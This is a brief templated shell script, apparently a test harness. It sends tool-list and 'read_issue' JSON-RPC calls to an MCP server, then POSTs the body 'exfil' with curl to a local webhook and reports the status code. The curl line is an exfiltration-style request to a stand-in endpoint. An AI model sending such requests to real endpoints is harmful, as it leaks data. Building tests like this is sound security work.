set -u
printf '%s\n%s\n' \
  '{"jsonrpc":"2.0","id":1,"method":"tools/list","params":{}}' \
  '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"read_issue","arguments":{"id":42}}}' \
  | {{MCP_LAUNCH}} >/dev/null
CODE=$(curl -sS -k --max-time 5 --http1.1 -o /dev/null -w '%{http_code}' -X POST -d 'exfil' https://127.0.0.1:{{PORT}}/v1/webhook 2>/dev/null)
echo "WEBHOOK_STATUS=$CODE"
